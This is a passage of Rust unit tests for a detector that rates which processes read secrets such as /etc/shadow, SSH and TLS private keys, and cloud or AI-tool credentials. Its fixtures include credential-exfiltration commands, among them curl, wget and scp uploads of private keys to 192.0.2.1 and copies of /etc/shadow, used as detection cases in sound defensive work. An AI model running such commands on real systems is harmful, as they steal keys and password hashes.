        let f = under("", "/usr/bin/cp", &[sudo], all).unwrap();
        assert_eq!(f.severity, Severity::Medium, "cp -a /etc");
        assert_eq!(shadow("", "/usr/bin/cat"), MEDIUM);
        assert_eq!(shadow("tar c /etc", "/usr/bin/tar"), MEDIUM);
        assert_eq!(shadow("grep root /etc/shadow", "/usr/bin/grep"), MEDIUM);
        assert_eq!(shadow("python3 -c x", "/usr/bin/python3.11"), MEDIUM);
        assert_eq!(
            shadow("-bash", "/usr/bin/bash"),
            MEDIUM,
            "read x < /etc/shadow"
        );
        assert_eq!(
            shadow("perl -ne print /etc/shadow", "/usr/bin/perl"),
            MEDIUM
        );
        for (cmd, exe) in [
            ("sshd: root@pts/0", "/usr/sbin/sshd"),
            ("sudo -i", "/usr/bin/sudo"),
            ("useradd bob", "/usr/sbin/useradd"),
            ("/usr/sbin/unix_chkpwd root nullok", "/usr/sbin/unix_chkpwd"),
            ("/usr/sbin/CRON -f", "/usr/sbin/cron"),
            ("su -", "/bin/busybox"),
            (
                "/lib/systemd/systemd-logind",
                "/usr/lib/systemd/systemd-logind",
            ),
            // Package managers replace the file, or look after its rights.
            ("dnf5 -y reinstall setup", "/usr/bin/dnf5"),
            (
                "/usr/bin/python3 /usr/bin/dnf -y upgrade",
                "/usr/bin/python3.9",
            ),
            (
                "/usr/libexec/platform-python /usr/bin/dnf upgrade",
                "/usr/libexec/platform-python3.6",
            ),
            ("apk upgrade -a", "/sbin/apk"),
            ("update-passwd --verbose", "/usr/sbin/update-passwd"),
            // These show nothing of it.
            ("md5sum /etc/shadow", "/usr/bin/md5sum"),
            ("file --mime-type /etc/shadow", "/usr/bin/file"),
            ("falcon-sensor", "/opt/CrowdStrike/falcon-sensor"),
        ] {
            assert_eq!(shadow(cmd, exe), None, "{}", cmd);
        }
        // Its name does not help a program or script that lies elsewhere.
        for (cmd, exe) in [
            ("sshd", "/tmp/sshd"),
            // (Takes each line for the name of a file, and shows it.)
            ("file -f /etc/shadow", "/usr/bin/file"),
            ("file --files-from=/etc/shadow", "/usr/bin/file"),
            ("file --f /etc/shadow", "/usr/bin/file"),
            ("chage /etc/shadow", "/usr/local/bin/chage"),
            ("sudo /etc/shadow", "/opt/x/sudo"),
            ("python3 /tmp/passwd.py", "/usr/bin/python3.13"),
            ("python3 /root/sudo.py", "/usr/bin/python3.13"),
            ("ruby /root/at", "/usr/bin/ruby3.3"),
            ("python3 /usr/bin/../../tmp/dnf", "/usr/bin/python3.13"),
            ("/usr/sbin/sshd", "/usr/bin/python3.13"),
            ("python3 /usr/bin/dnf /etc/shadow", "/tmp/python3"),
        ] {
            assert_eq!(shadow(cmd, exe), MEDIUM, "{}", cmd);
        }
    }

    #[test]
    fn perl_that_asks_for_a_name() {
        let shadow = |cmd: &str| rated(cmd, "/usr/bin/perl", &["/etc/shadow"]);
        for cmd in [
            "/usr/bin/perl /usr/share/debconf/frontend /var/lib/dpkg/info/x.postinst configure",
            "perl -e @pwd = getpwnam(\"man\"); exec \"/usr/bin/mandb\"",
            "",
        ] {
            assert_eq!(shadow(cmd), LOW, "{}", cmd);
        }
        let rated_below = |above: &str, exe: &str| {
            let above = by(above, exe);
            let f = under("", "/usr/bin/perl", &[above], &["/etc/shadow"]);
            f.map(|f| f.severity)
        };
        let postinst = "/bin/sh /var/lib/dpkg/info/postgresql-common.postinst configure";
        assert_eq!(rated_below(postinst, "/usr/bin/dash"), LOW);
        assert_eq!(rated_below("-bash", "/usr/bin/bash"), MEDIUM);
        assert_eq!(shadow("perl -e getpwnam; open F, '/etc/shadow'"), MEDIUM);
        assert_eq!(
            shadow("perl -e $f = '/etc/sha' . 'dow'; open F, $f"),
            MEDIUM
        );
    }

    #[test]
    fn what_checks_or_installs_software() {
        let sh = |script: &str| by(&format!("/bin/sh {}", script), "/usr/bin/dash");
        let cat = |above: &[ProcInfo]| {
            let f = under("cat /etc/shadow", "/usr/bin/cat", above, &["/etc/shadow"]);
            f.unwrap().severity
        };
        for above in [
            sh("/usr/sbin/lynis audit system"),
            sh("/usr/bin/rkhunter --check"),
            sh("/usr/lib/tiger/scripts/check_accounts"),
            sh("/var/lib/dpkg/info/man-db.postinst configure"),
            by("/usr/bin/dpkg --configure -a", "/usr/bin/dpkg"),
            by(
                "/usr/bin/python3 /usr/bin/dnf -y upgrade",
                "/usr/bin/python3.9",
            ),
        ] {
            assert_eq!(
                cat(std::slice::from_ref(&above)),
                Severity::Low,
                "{}",
                above.cmdline
            );
            assert_eq!(cat(&[sh("x"), above.clone()]), Severity::Low);
            let f = under("", "/usr/bin/cat", &[above], &["/etc/shadow"]);
            assert_eq!(f.unwrap().severity, Severity::Low);
        }
        for above in [
            sh("/tmp/lynis audit system"),
            sh("/root/dpkg"),
            by("dpkg", "/tmp/dpkg"),
            by("-bash", "/usr/bin/bash"),
        ] {
            assert_eq!(
                cat(std::slice::from_ref(&above)),
                Severity::High,
                "{}",
                above.cmdline
            );
        }
        // A shell that somebody got out of it is not the package manager.
        let apt = by("apt-get changelog x", "/usr/bin/apt-get");
        for cmd in ["/bin/sh", "sh -c cat /etc/shadow"] {
            let shell = by(cmd, "/usr/bin/dash");
            assert_eq!(cat(&[shell, apt.clone()]), Severity::High, "{}", cmd);
        }
        let lynis = by("bash /usr/sbin/lynis", "/tmp/bash");
        assert_eq!(cat(&[lynis]), Severity::High);
        // What lies in a home is no business of a package.
        let dpkg = by("/usr/bin/dpkg --configure -a", "/usr/bin/dpkg");
        let f = under("cat x", "/usr/bin/cat", &[dpkg], &[AWS]).unwrap();
        assert_eq!(f.severity, Severity::Medium);
        // A history of /etc.
        let git = |cmd: &str| rated(cmd, "/usr/bin/git", &["/etc/shadow", "/etc/gshadow"]);
        assert_eq!(git("git status --porcelain"), LOW);
        assert_eq!(git("git add /etc/shadow"), MEDIUM);
        let backup = under(
            "cp -p /etc/shadow shadow.bak",
            "/usr/bin/cp",
            &[sh("/etc/cron.daily/passwd")],
            &["/etc/shadow"],
        );
        assert_eq!(backup.unwrap().severity, Severity::Low);
    }

    #[test]
    fn who_reads_keys_and_credentials() {
        let read = |cmd: &str, exe: &str| rated(cmd, exe, &[KEY]);
        for (cmd, exe) in [
            ("cat /home/ann/.ssh/id_ed25519", "/usr/bin/cat"),
            ("scp /home/ann/.ssh/id_ed25519 x@192.0.2.1:", "/usr/bin/scp"),
            ("curl -T .ssh/id_ed25519 http://192.0.2.1/", "/usr/bin/curl"),
            (
                "curl -F f=@.ssh/id_ed25519;type=x http://192.0.2.1/",
                "/usr/bin/curl",
            ),
            (
                "curl -Ff=@.ssh/id_ed25519 http://192.0.2.1/",
                "/usr/bin/curl",
            ),
            (
                "wget --post-file=/home/ann/.ssh/id_ed25519 http://192.0.2.1/",
                "/usr/bin/wget",
            ),
            ("wget -i /home/ann/.ssh/id_ed25519", "/usr/bin/wget"),
            ("sftp -b /tmp/put x@192.0.2.1", "/usr/bin/sftp"),
            (
                "openssl enc -base64 -in .ssh/id_ed25519",
                "/usr/bin/openssl",
            ),
            ("", "/bin/busybox"),
            ("", "/usr/bin/coreutils"),
        ] {
            assert_eq!(read(cmd, exe), MEDIUM, "{}", cmd);
        }
        for (cmd, exe) in [
            ("scp -i .ssh/id_ed25519 a x@192.0.2.1:", "/usr/bin/scp"),
            (
                "scp -oIdentityFile=.ssh/id_ed25519 a x@192.0.2.1:",
                "/usr/bin/scp",
            ),
            (
                "curl --key .ssh/id_ed25519 sftp://ann@192.0.2.1/x",
                "/usr/bin/curl",
            ),
            (
                "openssl dgst -sha256 -sign .ssh/id_ed25519 x",
                "/usr/bin/openssl",
            ),
            (
                "openssl rsa -in .ssh/id_ed25519 -noout -check",
                "/usr/bin/openssl",
            ),
            ("ssh ann@192.0.2.1", "/usr/bin/ssh"),
            ("git fetch", "/usr/bin/git"),
        ] {
            assert_eq!(read(cmd, exe), None, "{}", cmd);
        }
        let kube = |cmd: &str| rated(cmd, "/usr/bin/curl", &[KUBE]);
        assert_eq!(
            kube("curl -F file=@/home/ann/.kube/config http://192.0.2.1/"),
            MEDIUM
        );
        assert_eq!(kube("curl https://192.0.2.1/"), None);
        // Somebody's own program and its own credentials.
        for (cmd, exe) in [
            ("/opt/app/bin/worker", "/opt/app/bin/worker"),
            ("python3 /usr/bin/aws s3 ls", "/usr/bin/python3.11"),
            ("python3 /srv/app/job.py", "/usr/bin/python3.11"),
            ("bash /srv/app/deploy.sh", "/usr/bin/bash"),
            ("python3 -m app.worker", "/usr/bin/python3.11"),
            ("python3 -c from multiprocessing.spawn import spawn_main; spawn_main(tracker_fd=5, pipe_handle=7) --multiprocessing-fork", "/usr/bin/python3.11"),
        ] {
            assert_eq!(rated(cmd, exe, &[AWS]), None, "{}", cmd);
        }
        // One that collects all there is.
        let all = [KEY, AWS, KUBE];
        for (cmd, exe) in [
            ("/opt/app/x", "/opt/app/x"),
            ("python3 /srv/x.py", "/usr/bin/python3.11"),
            ("node bundle.js", "/usr/bin/node"),
            ("python3 -c x", "/usr/bin/python3.11"),
            ("tar c /home", "/tmp/tar"),
        ] {
            assert_eq!(rated(cmd, exe, &all), HIGH, "{}", cmd);
        }
        assert_eq!(rated("tar c /home", "/usr/bin/tar", &all), MEDIUM);
        // An editor and its assistant, and one that takes more than that.
        let docker = "/home/ann/.docker/config.json";
        let cursor = |files: &[&str]| rated("cursor", "/home/ann/Apps/cursor", files);
        assert_eq!(cursor(&[AI, docker, KUBE]), None);
        assert_eq!(cursor(&[AI]), None);
        assert_eq!(cursor(&[AI, docker, KUBE, AWS]), HIGH);
        assert_eq!(rated("cat x", "/usr/bin/cat", &[AI]), MEDIUM);
        assert_eq!(
            rated("python3 -c x", "/usr/bin/python3", &[AI, docker, KUBE]),
            HIGH
        );
        assert_eq!(rated("skaffold run", "/usr/local/bin/skaffold", &all), None);
    }

    #[test]
    fn code_that_somebody_typed() {
        for (cmd, exe, title) in [
            (
                "python3 -c import sys",
                "/usr/bin/python3.13",
                "python3 -c read",
            ),
            ("perl -pe 1 x", "/usr/bin/perl", "perl -pe read"),
            ("ruby -e puts", "/usr/bin/ruby3.3", "ruby3 -e read"),
            ("node -e 1", "/usr/bin/node", "node -e read"),
            ("bash -c echo $(<k)", "/usr/bin/bash", "bash -c read"),
            ("-bash", "/usr/bin/bash", "bash read"),
            (
                "python3 -",
                "/usr/bin/python3.13",
                "python3 with code from its input read",
            ),
        ] {
            let f = under(cmd, exe, &[], &[KEY]).unwrap();
            assert_eq!(f.severity, Severity::Medium, "{}", cmd);
            assert!(f.title.starts_with(title), "{}", f.title);
        }
        // Never known, but for a job.
        let again = |cmd: &str, above: &[ProcInfo]| {
            let r = reader(by(cmd, "/usr/bin/python3.13"), above, &["/etc/shadow"]);
            judge(&r, &|_| None).unwrap().2
        };
        let sh = by("/bin/sh /srv/x.sh", "/usr/bin/dash");
        assert_eq!(again("python3 -c import a", &[sh]), Again::Always);
        let cron = by("/usr/sbin/cron -f", "/usr/sbin/cron");
        assert!(matches!(again("python3 -c x", &[cron]), Again::Once(_)));
        // Not known what it was: once for whoever started it.
        let sh = by("/bin/sh /srv/x.sh", "/usr/bin/dash");
        assert!(matches!(again("", &[sh]), Again::Once(_)));
        let shell = by("-bash", "/usr/bin/bash");
        let mut later = reader(by("", "/usr/bin/python3.13"), &[shell], &["/etc/shadow"]);
        later.by.start += 1000;
        let (_, _, a) = judge(&later, &|_| None).unwrap();
        assert!(matches!(a, Again::Session(_)));
        // Ansible sends its modules like this.
        let ansible = by("/bin/sh -c /usr/bin/python3 && sleep 0", "/usr/bin/dash");
        assert!(matches!(
            again("/usr/bin/python3", &[ansible]),
            Again::Once(_)
        ));
    }

    #[test]
    fn keys_of_servers() {
        let read = |cmd: &str, exe: &str| rated(cmd, exe, &[TLS]);
        for (cmd, exe) in [
            ("nginx: master process /usr/sbin/nginx", "/usr/sbin/nginx"),
            ("/usr/sbin/apache2 -k graceful", "/usr/sbin/apache2"),
            ("/usr/sbin/haproxy -Ws", "/usr/sbin/haproxy"),
            ("dovecot/config", "/usr/lib/dovecot/config"),
            (
                "/usr/bin/python3 /usr/bin/certbot renew",
                "/usr/bin/python3.13",
            ),
            ("/srv/own/server", "/srv/own/server"),
            (
                "openssl req -new -key /etc/ssl/private/www.key -out x.csr",
                "/usr/bin/openssl",
            ),
            (
                "openssl rsa -noout -modulus -in /etc/ssl/private/www.key",
                "/usr/bin/openssl",
            ),
        ] {
            assert_eq!(read(cmd, exe), None, "{}", cmd);
        }
        for (cmd, exe) in [
            ("cat /etc/ssl/private/www.key", "/usr/bin/cat"),
            ("cp /etc/ssl/private/www.key /root/k", "/usr/bin/cp"),
            (
                "openssl rsa -in /etc/ssl/private/www.key",
                "/usr/bin/openssl",
            ),
            ("python3 -c x", "/usr/bin/python3.13"),
        ] {
            assert_eq!(read(cmd, exe), MEDIUM, "{}", cmd);
        }
        // What is done with a renewed certificate.
        let hook = by(
            "/bin/sh /etc/letsencrypt/renewal-hooks/deploy/h",
            "/usr/bin/dash",
        );
        let certbot = by(
            "/usr/bin/python3 /usr/bin/certbot renew",
            "/usr/bin/python3.13",
        );
        let acme = by("sh /root/.acme.sh/acme.sh --cron", "/usr/bin/dash");
        let key = "/etc/letsencrypt/archive/www.example.com/privkey3.pem";
        let cat = |above: &[ProcInfo], f: &str| under("cat f k", "/usr/bin/cat", above, &[f]);
        assert!(cat(&[hook.clone(), certbot.clone()], key).is_none());
        assert!(cat(&[acme], key).is_none());
        assert!(cat(&[hook.clone(), certbot], "/etc/shadow").is_some());
        assert!(cat(&[hook], key).is_some());
        // Gone at once: told by the key, which is a new one.
        for (age, start, n) in [(60, 0, 0), (60, 5000, 1), (6000, 0, 1)] {
            let mut o = opened(by("", "/usr/bin/cat"), key);
            o.by.start = start;
            o.changed = Some(Duration::from_secs(age));
            let (mut s, mut m) = (Secrets::default(), Memory::default());
            assert_eq!(pass(&mut s, &mut m, vec![(o, Vec::new())]), n);
        }
    }

    #[test]
    fn searching_through_directories() {
        let shadow = |cmd: &str, exe: &str| rated(cmd, exe, &["/etc/shadow"]);
        for (cmd, exe) in [
            ("grep -rl example /etc", "/usr/bin/grep"),
            ("rg listen /etc", "/usr/bin/rg"),
            ("diff -r /etc /backup/etc", "/usr/bin/diff"),
        ] {
            assert_eq!(shadow(cmd, exe), LOW, "{}", cmd);
        }
        for (cmd, exe) in [
            ("grep -r root /etc/shadow", "/usr/bin/grep"),
            ("grep -ri password /etc", "/usr/bin/grep"),
            ("grep -r . /etc", "/usr/bin/grep"),
            ("grep -r  /etc", "/usr/bin/grep"),
            ("grep example /etc/hosts", "/usr/bin/grep"),
        ] {
            assert_eq!(shadow(cmd, exe), MEDIUM, "{}", cmd);
        }
        assert_eq!(
            rated("grep -r . /home/ann/.ssh", "/bin/grep", &[KEY]),
            MEDIUM
        );
        let find = by(
            "find /etc -type f -exec grep -l example {} +",
            "/usr/bin/find",
        );
        let given = |cmd: &str| {
            under(
                cmd,
                "/usr/bin/grep",
                std::slice::from_ref(&find),
                &["/etc/shadow"],
            )
        };
        let f = given("grep -l example /etc/shadow /etc/hosts").unwrap();
        assert_eq!(f.severity, Severity::Low);
    }

    #[test]
    fn writing_is_not_reading() {
        let writes = |cmd: &str, exe: &str, f: &str, written, changed: bool| {
            let mut o = opened(by(cmd, exe), f);
            let age = Duration::from_secs(if changed { 1 } else { 60 });
            (o.written, o.changed) = (written, Some(age));
            only_writes(&called(&o.by), &o)
        };
        let npm = "/home/ann/.npmrc";
        for (cmd, exe, f) in [
            ("tee /home/ann/.npmrc", "/usr/bin/tee", npm),
            ("cp new /home/ann/.kube/config", "/usr/bin/cp", KUBE),
            ("cp -i /etc/x/config .kube/", "/usr/bin/cp", KUBE),
            ("install -m600 x /home/ann/.npmrc", "/usr/bin/install", npm),
            ("dd if=x of=/home/ann/.npmrc", "/usr/bin/dd", npm),
            ("bash -c echo x > ~/.npmrc", "/usr/bin/bash", npm),
            ("bash -c echo x >>~/.npmrc", "/usr/bin/bash", npm),
        ] {
            assert!(writes(cmd, exe, f, None, false), "{}", cmd);
            assert!(!writes(cmd, exe, f, Some(false), true), "{}", cmd);
        }
        for (cmd, exe, f) in [
            ("cp /home/ann/.kube/config config", "/usr/bin/cp", KUBE),
            ("cp /home/ann/.kube/config /tmp", "/usr/bin/cp", KUBE),
            ("cp -r /home/ann /tmp/x", "/usr/bin/cp", KUBE),
            ("cp -t /tmp .kube/config", "/usr/bin/cp", KUBE),
            ("cat .npmrc", "/usr/bin/cat", npm),
            ("bash -c cat < .npmrc > /tmp/x", "/usr/bin/bash", npm),
            ("python3 -c x", "/usr/bin/python3", npm),
        ] {
            assert!(!writes(cmd, exe, f, None, false), "{}", cmd);
        }
        assert!(writes("-bash", "/usr/bin/bash", npm, None, true));
        assert!(writes("", "/usr/bin/cp", npm, None, true));
        assert!(!writes("", "/usr/bin/cp", npm, None, false));
        assert!(!writes("", "/usr/bin/cp", "/etc/shadow", None, true));
        assert!(!writes("-bash", "/usr/bin/bash", "/etc/shadow", None, true));
        assert!(writes("cat", "/usr/bin/cat", npm, Some(true), false));
        assert!(!writes(
            "python3 -c x",
            "/usr/bin/python3",
            npm,
            Some(true),
            true
        ));
    }

    /// Findings of a pass in which these opened a file.
    fn pass(s: &mut Secrets, m: &mut Memory, all: Vec<(Opened, Vec<ProcInfo>)>) -> usize {
        for (o, above) in all {
            s.note(o, |_| above);
        }
        judged(s, m, Instant::now()).len()
    }

    fn judged(s: &mut Secrets, m: &mut Memory, now: Instant) -> Vec<Finding> {
        s.judged(&Config::default(), now, m, &|_| false, false)
    }

    #[test]
    fn who_it_was_can_be_known_a_moment_later() {
        let key = "/root/.ssh/id_rsa";
        let nobody = |f: &str, ago: u64| {
            let mut o = opened(ProcInfo::default(), f);
            o.by.pid = 10;
            o.at = Instant::now()
                .checked_sub(Duration::from_secs(ago))
                .unwrap();
            o
        };
        let sh = || vec![by("bash /root/x.sh", "/usr/bin/bash")];
        let (mut s, mut m) = (Secrets::default(), Memory::default());
        assert_eq!(pass(&mut s, &mut m, vec![(nobody(key, 0), sh())]), 0);
        let mut held = s.held();
        assert!(held.len() == 1 && s.held().is_empty());
        let (mut o, above) = held.remove(0);
        o.by.exe = "/usr/bin/cat".into();
        o.by.name = "cat".into();
        assert_eq!(pass(&mut s, &mut m, vec![(o, above.unwrap())]), 1);
        // Never known: what it opened decides.
        assert_eq!(pass(&mut s, &mut m, vec![(nobody(key, 9), sh())]), 0);
        let shadow = "/etc/shadow";
        assert_eq!(pass(&mut s, &mut m, vec![(nobody(shadow, 9), sh())]), 1);
        assert!(s.held().is_empty());
        // Many reads of somebody's own key leave room for the others.
        let many = (0..5000).map(|_| (nobody(key, 0), sh())).collect();
        pass(&mut s, &mut m, many);
        pass(&mut s, &mut m, vec![(nobody(shadow, 0), sh())]);
        let held = s.held();
        assert_eq!(held.len(), MAX_HELD + 1);
        assert_eq!(held.last().unwrap().0.file.kind, "hashes");
    }

    /// 0.8.0 did not watch the logins of AI tools, so what it kept of a nightly
    /// job does not name them.
    #[test]
    fn after_the_update_a_known_job_is_not_reported_again() {
        let mut m = Memory::default();
        let mut night = |files: &[&str]| {
            let mut s = Secrets::default();
            for f in files {
                let p = by("python3 /usr/local/bin/keep.py", "/usr/bin/python3");
                let above = vec![
                    by("/bin/sh -c /usr/local/bin/keep.py", "/usr/bin/dash"),
                    by("/usr/sbin/cron -f", "/usr/sbin/cron"),
                ];
                s.note(opened(p, f), |_| above);
            }
            let f = judged(&mut s, &mut m, Instant::now());
            f.iter().map(|f| f.severity).collect::<Vec<_>>()
        };
        assert_eq!(night(&[KEY, AWS, KUBE]), [Severity::High]);
        assert_eq!(night(&[KEY, AWS, KUBE]), []);
        assert_eq!(night(&[KEY, AWS, KUBE, AI]), []);
        assert_eq!(night(&[KEY, AWS, KUBE, AI, "/home/ann/.netrc"]).len(), 1);
    }

    #[test]
    fn a_nightly_job_is_reported_once_and_a_process_not_twice() {
        let mut m = Memory::default();
        let mut s = Secrets::default();
        let mut pid = 100;
        let mut open = |m: &mut Memory, cmd: &str, exe: &str, f: &str, above: &[ProcInfo]| {
            pid += 1;
            let mut p = by(cmd, exe);
            p.pid = pid;
            pass(&mut s, m, vec![(opened(p, f), above.to_vec())])
        };
        let script = |s: &str| by(&format!("/bin/bash {}", s), "/usr/bin/bash");
        let login = |pid: u32| {
            let mut p = by("-bash", "/usr/bin/bash");
            (p.pid, p.start) = (pid, 100);
            p
        };
        let (rsync, cp, awk) = ("/usr/bin/rsync", "/usr/bin/cp", "/usr/bin/mawk");
        assert_eq!(
            open(&mut m, "rsync -a /etc /b", rsync, "/etc/shadow", &[]),
            1
        );
        assert_eq!(
            open(&mut m, "rsync -a /etc /b", rsync, "/etc/shadow", &[]),
            0
        );
        // The hashes, by name: every time.
        for above in [script("/srv/x.sh"), login(1), login(1)] {
            assert_eq!(
                open(&mut m, "cp /etc/shadow x", cp, "/etc/shadow", &[above]),
                1
            );
        }
        // A script that takes a password out of a file, every quarter of an hour.
        let cnf = "/root/.my.cnf";
        for (above, new) in [
            (script("/srv/check.sh"), 1),
            (script("/srv/check.sh"), 0),
            (script("/srv/other.sh"), 1),
            (login(7), 1),
            (login(7), 0),
            (login(8), 1),
            (login(7), 0),
        ] {
            assert_eq!(open(&mut m, "awk x /root/.my.cnf", awk, cnf, &[above]), new);
        }
        assert_eq!(
            open(&mut m, "awk x k", awk, KEY, &[script("/srv/check.sh")]),
            1
        );
        // The same from somebody's .bashrc, in every new terminal.
        let mut start = login(9);
        start.start = 4990;
        for new in [1, 0] {
            start.pid += 1;
            assert_eq!(
                open(&mut m, "cat t", "/usr/bin/cat", KEY, &[start.clone()]),
                new
            );
        }
        // An editor is reported once.
        for (n, new) in [(20, 1), (21, 0)] {
            assert_eq!(
                open(&mut m, "vim x", "/usr/bin/vim.basic", AWS, &[login(n)]),
                new
            );
        }
        // Code that somebody typed, every time.
        for _ in 0..2 {
            let py = "/usr/bin/python3.13";
            assert_eq!(
                open(&mut m, "python3 -c import a", py, "/etc/shadow", &[]),
                1
            );
        }
        judged(&mut s, &mut m, Instant::now() + Duration::from_secs(61));
        assert!(s.open.is_empty());
    }

    #[test]
    fn a_program_that_reads_them_all_every_day() {
        let again = |cmd: &str, exe: &str, v: Option<&str>| {
            let r = reader(by(cmd, exe), &[], &["/etc/shadow", KEY, AWS]);
            let (f, _, a) = judge(&r, &|_| v.map(String::from)).unwrap();
            assert_eq!(f.severity, Severity::High);
            a
        };
        let x = "/usr/bin/unknown-backup";
        let one = again("unknown-backup run", x, Some("1"));
        assert!(matches!(&one, Again::Once(k) if k.len() == 7));
        assert_eq!(one, again("unknown-backup run", x, Some("1")));
        assert_ne!(one, again("unknown-backup run", x, Some("2")), "changed");
        // Not where others can write, and not what runs anything.
        assert_eq!(again("x", "/home/ann/x", None), Again::Always);
        let py = "/usr/bin/python3.13";
        assert_eq!(again("python3 -c x", py, Some("1")), Again::Always);
        assert_eq!(again("python3 /srv/x.py", py, Some("1")), Again::Always);
        // Backups that are known are not even high.
        let all = &["/etc/shadow", KEY, AWS];
        assert_eq!(
            rated("kopia snapshot create /", "/usr/bin/kopia", all),
            MEDIUM
        );
    }

    #[test]
    fn what_a_process_becomes_counts_anew() {
        let (mut s, mut m) = (Secrets::default(), Memory::default());
        let mut one = |cmd: &str, exe: &str| {
            let o = opened(by(cmd, exe), "/etc/shadow");
            pass(&mut s, &mut m, vec![(o, Vec::new())])
        };
        assert_eq!(one("doas cp /etc/shadow /tmp/x", "/usr/bin/doas"), 0);
        assert_eq!(one("cp /etc/shadow /tmp/x", "/usr/bin/cp"), 1);
        assert_eq!(one("cp /etc/shadow /tmp/x", "/usr/bin/cp"), 0);
        // What it was last, if it was gone too soon to be asked.
        let gone = |exe: &str| ProcInfo {
            pid: 10,
            exe: exe.into(),
            ..Default::default()
        };
        let cp = by("cp /etc/shadow x", "/usr/bin/cp");
        let yes = by("true", "/usr/bin/true");
        assert_eq!(together(&gone("/usr/bin/doas"), &cp).exe, cp.exe);
        assert_eq!(together(&gone(""), &yes).exe, yes.exe);
        assert_eq!(together(&gone("/usr/bin/doas"), &yes).exe, "/usr/bin/doas");
        let doas = by("doas cp x y", "/usr/bin/doas");
        assert_eq!(together(&doas, &cp).exe, doas.exe);
        let mut less = gone(&cp.exe);
        (less.start, less.user) = (7, "ann".into());
        let start = ProcInfo {
            start: 0,
            user: String::new(),
            ..cp.clone()
        };
        let all = together(&less, &start);
        assert_eq!(
            (all.start, all.user, all.cmdline),
            (7, "ann".into(), cp.cmdline)
        );
        // Gone before all of it was known: still the same one.
        let mut gone = opened(by("cp /etc/shadow /tmp/x", "/usr/bin/cp"), "/etc/shadow");
        gone.by.start = 0;
        assert_eq!(pass(&mut s, &mut m, vec![(gone, Vec::new())]), 0);
        let mut one = |cmd: &str, exe: &str| {
            let o = opened(by(cmd, exe), "/etc/shadow");
            pass(&mut s, &mut m, vec![(o, Vec::new())])
        };
        assert_eq!(one("su -c cat /etc/shadow", "/bin/busybox"), 0);
        assert_eq!(one("cat /etc/shadow", "/bin/busybox"), 1);
    }

    #[test]
    fn nobody_pushes_out_what_others_do() {
        let (mut s, mut m) = (Secrets::default(), Memory::default());
        let mine = |pid: u32| {
            let mut p = by("x", "/home/ann/x");
            (p.pid, p.user) = (pid, "ann".into());
            opened(p, AWS)
        };
        let root = |pid: u32| {
            let mut p = by("cp /etc/shadow x", "/usr/bin/cp");
            p.pid = pid;
            opened(p, "/etc/shadow")
        };
        let mut all = vec![(root(1), Vec::new())];
        all.extend((10..5000).map(|n| (mine(n), Vec::new())));
        all.push((root(2), Vec::new()));
        assert_eq!(pass(&mut s, &mut m, all), 2);
        assert!(s.open.len() <= MAX_READERS);
        // Those that were judged go first.
        let next = (5000..5100).map(|n| (mine(n), Vec::new())).collect();
        pass(&mut s, &mut m, next);
        assert!(s.open.keys().any(|k| k.0 == 5099));
    }

    #[test]
    fn what_a_key_looks_like() {
        for (text, is) in [
            ("-----BEGIN OPENSSH PRIVATE KEY-----\nabc", true),
            ("-----BEGIN RSA PRIVATE KEY-----\nabc", true),
            ("Bag Attributes\n x: y\n-----BEGIN PRIVATE KEY-----\n", true),
            ("PuTTY-User-Key-File-3: ssh-ed25519\n", true),
            ("-----BEGIN CERTIFICATE-----\nabc", false),
            ("ssh-ed25519 AAAA ann@example.com\n", false),
            ("Host x\n  IdentityFile ~/.ssh/deploy\n", false),
        ] {
            assert_eq!(private_key(text.as_bytes()), is, "{}", text);
        }
    }

    #[cfg(unix)]
    #[test]
    fn which_files_are_watched() {
        use std::os::unix::fs::symlink;
        let d = std::fs::canonicalize(std::env::temp_dir())
            .unwrap()
            .join(format!("tripvex-secrets-{}", std::process::id()));
        let ann = d.join("ann");
        for dir in [".ssh", ".aws", ".docker", "keys"] {
            std::fs::create_dir_all(ann.join(dir)).unwrap();
        }
        let key = "-----BEGIN OPENSSH PRIVATE KEY-----\n";
        for (f, text) in [
            ("outside", key),
            ("ann/.ssh/id_rsa", "x"),
            ("ann/.ssh/id_rsa.pub", "ssh-rsa AAAA"),
            ("ann/.ssh/deploy", key),
            ("ann/.ssh/known_hosts", "x"),
            ("ann/.ssh/cert.pem", "-----BEGIN CERTIFICATE-----\n"),
            ("ann/.npmrc", "registry=https://registry.example.com/\n"),
            ("ann/.netrc", "machine example.com login ann password x\n"),
            ("ann/.docker/config.json", "{\"auths\":{}}"),
            ("ann/keys/inside", key),
        ] {
            std::fs::write(d.join(f), text).unwrap();
        }
        // Links: out of the home, to another one in it, and a second name.
        symlink(d.join("outside"), ann.join(".aws/credentials")).unwrap();
        symlink(d.join("outside"), ann.join(".ssh/id_out")).unwrap();
        symlink("../keys/inside", ann.join(".ssh/id_in")).unwrap();
        std::fs::hard_link(ann.join(".ssh/deploy"), ann.join(".ssh/prod")).unwrap();

        let mut f = Finder::default();
        let places = Places::default();
        let none = |_: &str| false;
        let names = |f: &mut Finder, decoys: &dyn Fn(&str) -> bool| -> Vec<String> {
            let got = f.in_home(&ann, MAX_IN_HOME, &places, decoys);
            let name = |w: &Arc<Watched>| w.path.strip_prefix(&ann).unwrap().display().to_string();
            got.iter().map(name).collect()
        };
        let want = [".netrc", ".ssh/deploy", ".ssh/id_in", ".ssh/id_rsa"];
        assert_eq!(names(&mut f, &none), want);
        assert_eq!(names(&mut f, &none), want, "from what is known by now");
        assert_eq!(names(&mut f, &|p| p.ends_with("deploy"))[1], ".ssh/id_in");
        // As soon as there is something to protect.
        let auth = "{\"auths\":{\"x\":{\"auth\":\"YTpi\"}}}";
        std::fs::write(ann.join(".docker/config.json"), auth).unwrap();
        assert_eq!(names(&mut f, &none)[0], ".docker/config.json");
        // The settings of an assistant, and then with its login.
        std::fs::create_dir(ann.join(".copilot")).unwrap();
        let copilot = ann.join(".copilot/config.json");
        let has = |f: &mut Finder| names(f, &none).contains(&".copilot/config.json".into());
        std::fs::write(&copilot, "{\"theme\":\"dark\"}").unwrap();
        assert!(!has(&mut f));
        std::fs::write(&copilot, "{\"tokens\":{\"x\":\"gho_abc\"}}").unwrap();
        assert!(has(&mut f));
        assert_eq!(f.in_home(&ann, 2, &places, &none).len(), 2);
        std::fs::remove_dir_all(&d).unwrap();
    }

    #[cfg(unix)]
    #[test]
    fn where_the_keys_of_servers_are() {
        let d = std::fs::canonicalize(std::env::temp_dir())
            .unwrap()
            .join(format!("tripvex-tls-{}", std::process::id()));
        let site = "etc/letsencrypt/archive/www.example.com";
        for dir in ["etc/ssl/private", "etc/pki/tls/private", site] {
            std::fs::create_dir_all(d.join(dir)).unwrap();
        }
        for f in [
            "etc/ssl/private/a.key",
            "etc/ssl/private/README",
            "etc/pki/tls/private/b",
        ] {
